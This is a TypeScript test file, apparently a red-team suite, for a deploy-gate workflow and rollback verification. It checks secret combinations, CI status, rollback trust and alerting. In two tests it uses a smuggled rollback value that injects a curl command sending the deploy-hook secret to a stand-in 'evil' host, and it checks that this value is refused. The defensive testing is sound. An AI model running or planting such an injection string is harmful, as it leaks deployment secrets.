// Red-team RT-P0A-01, -02, -04, -05, -14c, -15, -21 (plan ST0.02.04 HOW d-f, 06 LG-3).
// The deploy workflow is a thin shell around scripts/ops/deploy-gate.mjs; every path of
// the workflow (secret combinations, CI wait, main HEAD, rollback trust, alerts) is
// driven here through injected I/O, so the hook can be shown NOT to fire.
import { test } from 'node:test'
import assert from 'node:assert/strict'
import fs from 'node:fs'
import os from 'node:os'
import path from 'node:path'
import { execFileSync } from 'node:child_process'
// @ts-expect-error plain ESM script without types
import { deployPlan, ciVerdict, runGate, REQUIRED_CHECKS } from '../../scripts/ops/deploy-gate.mjs'
// @ts-expect-error plain ESM script without types
import { isFullSha, servedByPostDeploy, parsePairs, verifyRollback, readJudgedFromMain } from '../../scripts/ops/rollback-verify.mjs'

const REPO = 'RIG-360-MEDIA/RIG-FORGE'
const SHA = 'a'.repeat(40)
const OLD = 'b'.repeat(40)
const H1 = '1'.repeat(64)
const H2 = '2'.repeat(64)
const MAIN = 'refs/heads/main'

type Run = Record<string, unknown>
const servedRun = (over: Run = {}): Run => ({
  path: '.github/workflows/post-deploy.yml', head_branch: 'main', head_sha: OLD, conclusion: 'success',
  status: 'completed', event: 'push', head_repository: { full_name: REPO }, ...over,
})
const greenChecks = () => REQUIRED_CHECKS.map((name: string, i: number) => ({ id: i + 1, name, status: 'completed', conclusion: 'success', app: { slug: 'github-actions' } }))
const judged = (pairs: unknown[]) => JSON.stringify({ pairs })

// ---------------------------------------------------------------- deployPlan
test('RT-P0A-04: a run from any ref but main is refused before anything else', () => {
  const p = deployPlan({ ref: 'refs/heads/feature', hookSet: true, dbUrlSet: true, rollbackSha: '' })
  assert.equal(p.mode, 'refuse'); assert.equal(p.code, 2)
})
test('RT-P0A-01: hook set, DB secret missing -> refuse (exit 2), never deploy', () => {
  const p = deployPlan({ ref: MAIN, hookSet: true, dbUrlSet: false, rollbackSha: '' })
  assert.equal(p.mode, 'refuse'); assert.equal(p.code, 2)
})
test('RT-P0A-01: hook unset, DB unset -> inert (nothing checked, nothing deployed)', () => {
  const p = deployPlan({ ref: MAIN, hookSet: false, dbUrlSet: false, rollbackSha: '' })
  assert.equal(p.mode, 'skip'); assert.equal(p.code, 0)
})
test('RT-P0A-01: hook unset, DB set -> report only', () => {
  assert.equal(deployPlan({ ref: MAIN, hookSet: false, dbUrlSet: true, rollbackSha: '' }).mode, 'report-only')
})
test('RT-P0A-01: hook set, DB set -> forward deploy', () => {
  assert.equal(deployPlan({ ref: MAIN, hookSet: true, dbUrlSet: true, rollbackSha: '' }).mode, 'forward')
})
test('RT-P0A-04: rollback input must be a full 40-hex SHA (no shell text)', () => {
  for (const bad of ['x"; curl http://evil/$RENDER_DEPLOY_HOOK', 'abc123', 'A'.repeat(40), SHA + '\n', 'main']) {
    const p = deployPlan({ ref: MAIN, hookSet: true, dbUrlSet: true, rollbackSha: bad })
    assert.equal(p.mode, 'refuse', bad); assert.equal(p.code, 2)
  }
  assert.equal(deployPlan({ ref: MAIN, hookSet: true, dbUrlSet: false, rollbackSha: SHA }).mode, 'rollback')
  assert.equal(deployPlan({ ref: MAIN, hookSet: false, dbUrlSet: true, rollbackSha: SHA }).mode, 'refuse')
})

// ---------------------------------------------------------------- ciVerdict
test('RT-P0A-05: CI verdict needs every required job green on that commit', () => {
  assert.equal(ciVerdict(greenChecks()).state, 'success')
  assert.equal(ciVerdict(greenChecks().slice(1)).state, 'pending')
  const red = greenChecks(); red[2] = { ...red[2], conclusion: 'failure' }
  assert.equal(ciVerdict(red).state, 'failure')
  const skipped = greenChecks(); skipped[0] = { ...skipped[0], conclusion: 'skipped' }
  assert.equal(ciVerdict(skipped).state, 'failure')
  const running = greenChecks(); running[1] = { ...running[1], status: 'in_progress', conclusion: null }
  assert.equal(ciVerdict(running).state, 'pending')
})
test('RT-P0A-05: a re-run counts by its latest attempt; checks from other apps are ignored', () => {
  const runs = greenChecks()
  runs.push({ id: 1, name: 'check', status: 'completed', conclusion: 'success', app: { slug: 'github-actions' } })
  runs[0] = { ...runs[0], id: 0, conclusion: 'failure' }
  assert.equal(ciVerdict(runs).state, 'success')
  const fake = greenChecks().map((r: Run) => ({ ...r, app: { slug: 'someone-elses-app' } }))
  assert.equal(ciVerdict(fake).state, 'pending')
})

// ---------------------------------------------------------------- rollback trust
test('RT-P0A-02: SHA validation', () => {
  assert.ok(isFullSha(SHA)); assert.ok(!isFullSha('abc')); assert.ok(!isFullSha(SHA.toUpperCase())); assert.ok(!isFullSha(undefined))
})
test('RT-P0A-02: "served" only from a successful post-deploy run on main for that exact commit', () => {
  assert.ok(servedByPostDeploy([servedRun()], OLD, REPO))
  assert.ok(!servedByPostDeploy([servedRun({ head_branch: 'feat/x' })], OLD, REPO))
  assert.ok(!servedByPostDeploy([servedRun({ path: '.github/workflows/fake-post-deploy.yml' })], OLD, REPO))
  assert.ok(!servedByPostDeploy([servedRun({ conclusion: 'failure' })], OLD, REPO))
  assert.ok(!servedByPostDeploy([servedRun({ event: 'pull_request' })], OLD, REPO))
  assert.ok(!servedByPostDeploy([servedRun({ head_repository: { full_name: 'someone/fork' } })], OLD, REPO))
  assert.ok(!servedByPostDeploy([servedRun()], SHA, REPO))
})
test('RT-P0A-02: pairs file parsing ignores self-declared fields and malformed hashes', () => {
  const pairs = parsePairs(judged([{ code_tree_hash: H1, config_hash: H2 }, { code_tree_hash: 'x', config_hash: H2 }, { commit: OLD, served: true }]))
  assert.deepEqual(pairs, [{ code_tree_hash: H1, config_hash: H2 }])
  assert.deepEqual(parsePairs('not json'), [])
  assert.deepEqual(parsePairs(null), [])
})
const goodFacts = () => ({ sha: OLD, repo: REPO, runs: [servedRun()], onMain: true, judgedText: judged([{ code_tree_hash: H1, config_hash: H2 }]), codeTreeHash: H1, configHash: H2 })
test('RT-P0A-02: a served commit on main whose recomputed pair is recorded on main -> rollback allowed', () => {
  const v = verifyRollback(goodFacts())
  assert.equal(v.previouslyServed, true); assert.equal(v.pairRecorded, true); assert.deepEqual(v.reasons, [])
})
test('RT-P0A-02: a forged "served: true" entry in the file is refused (never served by the workflow)', () => {
  const v = verifyRollback({ ...goodFacts(), runs: [], judgedText: judged([{ commit: OLD, served: true, code_tree_hash: H1, config_hash: H2 }]) })
  assert.equal(v.previouslyServed, false)
})
test('RT-P0A-02: a pair whose code_tree_hash cannot be recomputed, or differs, is refused', () => {
  assert.equal(verifyRollback({ ...goodFacts(), codeTreeHash: null }).pairRecorded, false)
  assert.equal(verifyRollback({ ...goodFacts(), codeTreeHash: '3'.repeat(64) }).pairRecorded, false)
})
test('RT-P0A-02: a live config_hash that is unknown or not paired is refused', () => {
  assert.equal(verifyRollback({ ...goodFacts(), configHash: null }).pairRecorded, false)
  assert.equal(verifyRollback({ ...goodFacts(), configHash: '4'.repeat(64) }).pairRecorded, false)
})
test('RT-P0A-02: a commit that is not on main is refused', () => {
  assert.equal(verifyRollback({ ...goodFacts(), onMain: false }).previouslyServed, false)
})
test('RT-P0A-02: judged-hashes.json is read from origin/main, never from the checked-out branch', () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'judged-'))
  const g = (...a: string[]) => execFileSync('git', ['-C', dir, '-c', 'user.email=t@t', '-c', 'user.name=t', '-c', 'commit.gpgsign=false', ...a], { encoding: 'utf8' })
  try {
    g('init', '-q', '-b', 'main')
    fs.mkdirSync(path.join(dir, 'config'))
    fs.writeFileSync(path.join(dir, 'config/judged-hashes.json'), judged([{ code_tree_hash: H1, config_hash: H2 }]))
    g('add', '.'); g('commit', '-q', '-m', 'main pair')
    g('update-ref', 'refs/remotes/origin/main', 'HEAD')
    g('checkout', '-q', '-b', 'attack')
    fs.writeFileSync(path.join(dir, 'config/judged-hashes.json'), judged([{ code_tree_hash: H1, config_hash: H2 }, { code_tree_hash: '5'.repeat(64), config_hash: H2 }]))
    g('commit', '-q', '-am', 'forged pair on a branch')
    const text = readJudgedFromMain(dir)
    assert.equal(parsePairs(text).length, 1)
    assert.ok(!String(text).includes('5'.repeat(64)))
  } finally {
    fs.rmSync(dir, { recursive: true, force: true })
  }
})

// ---------------------------------------------------------------- runGate (the workflow)
function fakeIo(over: Record<string, unknown> = {}) {
  const calls: { hook: string[], alerts: Array<{ title: string, body: string }>, checks: string[][], ciPolls: number, logs: string[] } = { hook: [], alerts: [], checks: [], ciPolls: 0, logs: [] }
  const io = {
    log: (s: string) => calls.logs.push(s),
    error: (s: string) => calls.logs.push(s),
    sleep: async () => {},
    checkRuns: async () => { calls.ciPolls++; return greenChecks() },
    mainHead: async () => SHA,
    runDeployCheck: async (argv: string[]) => { calls.checks.push(argv); return 0 },
    rollbackFacts: async (sha: string) => ({ ...goodFacts(), sha }),
    triggerHook: async (sha: string) => { calls.hook.push(sha) },
    alert: async (a: { title: string, body: string }) => { calls.alerts.push(a); return true },
    ...over,
  }
  return { io, calls }
}
const env = (over: Record<string, string> = {}) => ({ GITHUB_REF: MAIN, GITHUB_SHA: SHA, GITHUB_REPOSITORY: REPO, RENDER_DEPLOY_HOOK: 'set', DEPLOY_CHECK_DATABASE_URL: 'set', ROLLBACK_SHA: '', CI_WAIT_MINUTES: '1', ...over })

test('RT-P0A-01 workflow: hook set + DB secret missing -> exit 2, no check, no hook, alert', async () => {
  const { io, calls } = fakeIo()
  assert.equal(await runGate(env({ DEPLOY_CHECK_DATABASE_URL: '' }), io), 2)
  assert.deepEqual(calls.hook, []); assert.deepEqual(calls.checks, []); assert.equal(calls.alerts.length, 1)
})
test('RT-P0A-01 workflow: no hook, no DB -> exit 0, nothing run', async () => {
  const { io, calls } = fakeIo()
  assert.equal(await runGate(env({ RENDER_DEPLOY_HOOK: '', DEPLOY_CHECK_DATABASE_URL: '' }), io), 0)
  assert.deepEqual(calls.hook, []); assert.deepEqual(calls.checks, [])
})
test('RT-P0A-01 workflow: no hook, DB set -> check reported, no hook', async () => {
  const { io, calls } = fakeIo()
  assert.equal(await runGate(env({ RENDER_DEPLOY_HOOK: '' }), io), 0)
  assert.equal(calls.checks.length, 1); assert.deepEqual(calls.hook, [])
})
test('RT-P0A-01/-05 workflow: hook + DB, CI green, check OK -> hook fires for this commit', async () => {
  const { io, calls } = fakeIo()
  assert.equal(await runGate(env(), io), 0)
  assert.deepEqual(calls.hook, [SHA]); assert.ok(calls.checks[0].includes('--require-lock-table'))
})
test('ST0.02.04: deploy-check refuses -> no hook, exit 1, alert', async () => {
  const { io, calls } = fakeIo({ runDeployCheck: async () => 1 })
  assert.equal(await runGate(env(), io), 1)
  assert.deepEqual(calls.hook, []); assert.equal(calls.alerts.length, 1)
})
test('RT-P0A-05 workflow: red CI on the commit -> no hook, no check', async () => {
  const red = greenChecks(); red[0] = { ...red[0], conclusion: 'failure' }
  const { io, calls } = fakeIo({ checkRuns: async () => red })
  assert.equal(await runGate(env(), io), 1)
  assert.deepEqual(calls.hook, []); assert.deepEqual(calls.checks, [])
})
test('RT-P0A-05 workflow: CI pending is waited for, then deploys', async () => {
  let n = 0
  const { io, calls } = fakeIo({ checkRuns: async () => (++n < 3 ? greenChecks().slice(1) : greenChecks()) })
  assert.equal(await runGate(env(), io), 0)
  assert.equal(n, 3); assert.deepEqual(calls.hook, [SHA])
})
test('RT-P0A-05 workflow: CI never finishes -> refused after the wait, no hook', async () => {
  const { io, calls } = fakeIo({ checkRuns: async () => [] })
  assert.equal(await runGate(env({ CI_WAIT_MINUTES: '0' }), io), 1)
  assert.deepEqual(calls.hook, [])
})
test('RT-P0A-04 workflow: main moved on -> this commit is not deployed (the newer run deploys)', async () => {
  const { io, calls } = fakeIo({ mainHead: async () => OLD })
  assert.equal(await runGate(env(), io), 0)
  assert.deepEqual(calls.hook, [])
})
test('RT-P0A-04 workflow: injected rollback text never reaches the hook', async () => {
  const { io, calls } = fakeIo()
  assert.equal(await runGate(env({ ROLLBACK_SHA: 'x"; curl http://evil/$RENDER_DEPLOY_HOOK' }), io), 2)
  assert.deepEqual(calls.hook, [])
})
test('RT-P0A-02 workflow: valid rollback skips CI and the DB check, deploys that commit, alerts', async () => {
  const { io, calls } = fakeIo({ runDeployCheck: async () => { throw new Error('must not run') }, checkRuns: async () => { throw new Error('must not wait for CI') } })
  assert.equal(await runGate(env({ ROLLBACK_SHA: OLD, DEPLOY_CHECK_DATABASE_URL: '' }), io), 0)
  assert.deepEqual(calls.hook, [OLD]); assert.equal(calls.alerts.length, 1); assert.match(calls.alerts[0].title, /rollback/i)
})
test('RT-P0A-02 workflow: forged rollback (never served) -> refused, no hook, alert', async () => {
  const { io, calls } = fakeIo({ rollbackFacts: async (sha: string) => ({ ...goodFacts(), sha, runs: [] }) })
  assert.equal(await runGate(env({ ROLLBACK_SHA: OLD }), io), 1)
  assert.deepEqual(calls.hook, []); assert.equal(calls.alerts.length, 1)
})
test('RT-P0A-14c workflow: a rollback whose alert cannot be sent still deploys but the job fails', async () => {
  const { io, calls } = fakeIo({ alert: async () => false })
  assert.equal(await runGate(env({ ROLLBACK_SHA: OLD }), io), 3)
  assert.deepEqual(calls.hook, [OLD])
})
test('the hook URL is never logged', async () => {
  const { io, calls } = fakeIo()
  await runGate(env({ RENDER_DEPLOY_HOOK: 'https://api.render.com/deploy/srv-secret?key=k' }), io)
  assert.ok(!calls.logs.join('\n').includes('srv-secret'))
})
